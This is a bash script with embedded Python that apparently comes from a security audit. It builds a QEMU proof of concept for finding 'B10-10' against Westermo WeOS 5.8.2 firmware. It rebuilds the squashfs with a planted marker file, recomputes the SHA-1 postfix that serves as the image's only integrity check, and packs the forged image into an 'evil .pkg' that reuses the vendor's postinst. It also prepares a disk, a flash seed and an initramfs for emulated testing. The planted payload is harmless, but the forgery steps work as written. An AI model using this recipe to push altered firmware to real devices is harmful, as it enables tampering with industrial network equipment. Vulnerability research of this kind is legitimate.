#!/usr/bin/env bash
# Build forged WeOS images + evil .pkg + PoC disk + initramfs + flash seed for the B10-10 QEMU PoC.
# Everything is written below $W (report_dir/_work). Vendor inputs are read-only.
set -euo pipefail
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
W=$1                         # .../_work
LAB=$W/lab
D=$W/sq/Dagger               # reference extraction (never modified here)
ORIG=$W/deb/upgrade/Dagger/Standard/WeOS-dagger-5.8.2.bin
BAREBOX=$W/deb/upgrade/Dagger/common/barebox-dagger-2017.12.0-4.bin
OUT=$W/poc
mkdir -p "$OUT"

# 1. staging tree with one planted file ------------------------------------
rm -rf "$W/stage"
cp -a "$D" "$W/stage"
printf '%s\n' 'B10-10 PoC marker: this file is not part of a genuine Westermo WeOS 5.8.2 image.' \
  'It was added by the auditor before rebuilding the squashfs and recomputing the 20-byte SHA-1 postfix.' \
  > "$W/stage/boot/POC-B10-10.txt"

# 2. rebuild squashfs (gzip: kernel 4.19.58 has CONFIG_SQUASHFS_ZLIB=y) -----
mksquashfs "$W/stage" "$OUT/forged.img" -noappend -all-root -no-xattrs -comp gzip -b 131072 \
  -processors 8 -no-progress >"$OUT/mksquashfs.log" 2>&1 || { tail -5 "$OUT/mksquashfs.log"; exit 1; }

# 3. images: forged (recomputed SHA-1) and stale (vendor digest kept) -------
# Vendor layout: squashfs data [0, bytes_used) + 20-byte SHA-1 of that data + zero padding to 4 KiB.
# mksquashfs >= 4.6 pads its output past bytes_used, so the postfix must be placed at bytes_used.
python3 -I - "$OUT/forged.img" "$ORIG" "$OUT" <<'EOF2'
import sys, hashlib, struct
forged, orig, out = sys.argv[1:4]
raw = open(forged,'rb').read()
bu = struct.unpack_from('<Q', raw, 40)[0]
img = raw[:bu]
od = open(orig,'rb').read()
obu = struct.unpack_from('<Q', od, 40)[0]
old_digest = od[obu:obu+20]
assert hashlib.sha1(od[:obu]).digest() == old_digest
new_digest = hashlib.sha1(img).digest()
def pad(b):
    return b + b'\0' * ((-len(b)) % 4096)
open(out+'/forged.bin','wb').write(pad(img + new_digest))
open(out+'/stale.bin','wb').write(pad(img + old_digest))
print('mksquashfs output %d bytes, squashfs bytes_used=%d, trailing pad %d bytes' % (len(raw), bu, len(raw)-bu))
print('forged: sha1(data)=%s' % new_digest.hex())
print('vendor: sha1(data)=%s (kept in stale.bin over the attacker data)' % old_digest.hex())
open(out+'/forged.data', 'wb').write(img)
EOF2

# 4. evil .pkg: vendor control.tar.gz (unmodified postinst) + attacker data --
rm -rf "$W/deb-evil" && mkdir -p "$W/deb-evil/upgrade/Dagger/Standard" "$W/deb-evil/upgrade/Dagger/common"
cp "$OUT/forged.bin" "$W/deb-evil/upgrade/Dagger/Standard/WeOS-dagger-5.8.2.bin"
cp "$BAREBOX" "$W/deb-evil/upgrade/Dagger/common/barebox-dagger-2017.12.0-4.bin"
ln -s ../common/barebox-dagger-2017.12.0-4.bin "$W/deb-evil/upgrade/Dagger/Standard/barebox-dagger-2017.12.0-4.bin"
ar p "$W/pkg/WeOS-5.8.2/WeOS-5.8.2.pkg" control.tar.gz > "$W/deb-evil/control.tar.gz"
python3 -I - "$W/deb-evil" "$OUT/B10-10.pkg" <<'EOF'
import sys, os, tarfile, io
root, pkg = sys.argv[1:3]
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode='w:gz', format=tarfile.GNU_FORMAT) as tar:
    names = ['./', './upgrade/', './upgrade/Dagger/', './upgrade/Dagger/Standard/',
             './upgrade/Dagger/Standard/WeOS-dagger-5.8.2.bin',
             './upgrade/Dagger/Standard/barebox-dagger-2017.12.0-4.bin',
             './upgrade/Dagger/common/', './upgrade/Dagger/common/barebox-dagger-2017.12.0-4.bin']
    for n in names:
        ti = tar.gettarinfo(os.path.join(root, n), arcname=n)
        ti.uid = ti.gid = 0; ti.uname = ti.gname = 'root'; ti.mtime = 1612290000
        if ti.isfile():
            with open(os.path.join(root, n), 'rb') as f: tar.addfile(ti, f)
        else:
            tar.addfile(ti)
data = buf.getvalue()
open(os.path.join(root, 'data.tar.gz'), 'wb').write(data)
def member(name, payload):
    h = ('%-16s%-12s%-6s%-6s%-8s%-10d' % (name, '0', '0', '0', '100644', len(payload))).encode() + b'`\n'
    return h + payload + (b'\n' if len(payload) % 2 else b'')
ar = b'!<arch>\n'
for name, path in [('debian-binary', None), ('control.tar.gz', 'control.tar.gz'), ('data.tar.gz', 'data.tar.gz')]:
    payload = b'2.0\n' if path is None else open(os.path.join(root, path), 'rb').read()
    ar += member(name, payload)
open(pkg, 'wb').write(ar)
print('evil pkg bytes=%d' % len(ar))
EOF
echo "postinst inside evil pkg: $(ar p "$OUT/B10-10.pkg" control.tar.gz | tar xzO ./postinst | sha256sum | cut -c1-64)"
echo "postinst inside vendor pkg: $(ar p "$W/pkg/WeOS-5.8.2/WeOS-5.8.2.pkg" control.tar.gz | tar xzO ./postinst | sha256sum | cut -c1-64)"
ar tv "$OUT/B10-10.pkg"
ar p "$OUT/B10-10.pkg" data.tar.gz | tar tzvf -

# 5. PoC payload disk: four 32 MiB slots -----------------------------------
python3 -I - "$OUT" "$ORIG" <<'EOF'
import sys
out, orig = sys.argv[1:3]
files = [('FORGED_BIN', out+'/forged.bin'), ('STALE_BIN', out+'/stale.bin'), ('B10_10_PKG', out+'/B10-10.pkg'), ('ORIG_BIN', orig)]
sizes = {}
with open(out+'/poc.bin', 'wb') as f:
    for slot, (name, path) in enumerate(files):
        b = open(path, 'rb').read()
        assert len(b) <= 32*1024*1024, name
        f.seek(slot*32*1024*1024); f.write(b)
        sizes[name] = len(b)
import hashlib
sh = {n: hashlib.sha256(open(p, 'rb').read()).hexdigest() for n, p in files}
open(out+'/sizes.sh', 'w').write(''.join('SZ_%s=%d\n' % (n, s) for n, s in sizes.items()) + ''.join('%s_SHA=%s\n' % (n, sh[n]) for n, _ in files))
print(sizes)
EOF

# 6. flash seed (same recipe as the Codex boot record) ----------------------
python3 -I - "$ORIG" "$BAREBOX" "$W/flash.bin" <<'EOF'
import sys
fw, bb, dst = sys.argv[1:4]
fw = open(fw,'rb').read(); bb = open(bb,'rb').read()
assert len(fw) <= 0x3800000 and len(bb) <= 0xc0000
with open(dst, 'wb') as f:
    for i in range(128): f.write(b'\xff'*1048576)
    for off, blob in [(0, bb), (0x100000, fw), (0x3900000, fw)]:
        f.seek(off); f.write(blob)
EOF

# 7. initramfs (same recipe as the final Codex boot) ------------------------
rm -rf "$W/initrd" && mkdir -p "$W/initrd/Dagger/lab"
cp -a "$D/bin" "$D/sbin" "$D/lib" "$W/initrd/Dagger/"
mkdir -p "$W/initrd/Dagger/dev" "$W/initrd/Dagger/proc" "$W/initrd/Dagger/sys" "$W/initrd/Dagger/tmp" "$W/initrd/Dagger/run" "$W/initrd/Dagger/mnt"
cp "$LAB/mtd-boot" "$W/initrd/Dagger/lab-init"
cp "$LAB/mtd-boot" "$W/initrd/Dagger/init"
{ printf '%s\n' '#!/bin/sh'; cat "$OUT/sizes.sh"; tail -n +2 "$LAB/guest-poc.head"; cat "$LAB/guest-poc.body"; } > "$W/initrd/Dagger/lab/poc"
chmod 755 "$W/initrd/Dagger/init" "$W/initrd/Dagger/lab-init" "$W/initrd/Dagger/lab/poc"
( cd "$W/initrd/Dagger"
  { printf '%s\0' . dev proc sys tmp run mnt lab lab/poc init lab-init
    find bin sbin lib -maxdepth 1 \( ! -type d -o -name bin -o -name sbin -o -name lib \) -print0
  } | sort -zu | cpio --null -o --owner=0:0 -H newc ) 2>/dev/null | gzip -1 > "$W/initrd.cpio.gz"
ls -la "$W/initrd.cpio.gz" "$OUT" "$W/flash.bin"
sha256sum "$OUT"/forged.bin "$OUT"/stale.bin "$OUT"/B10-10.pkg "$ORIG" | sed "s#$W/##"
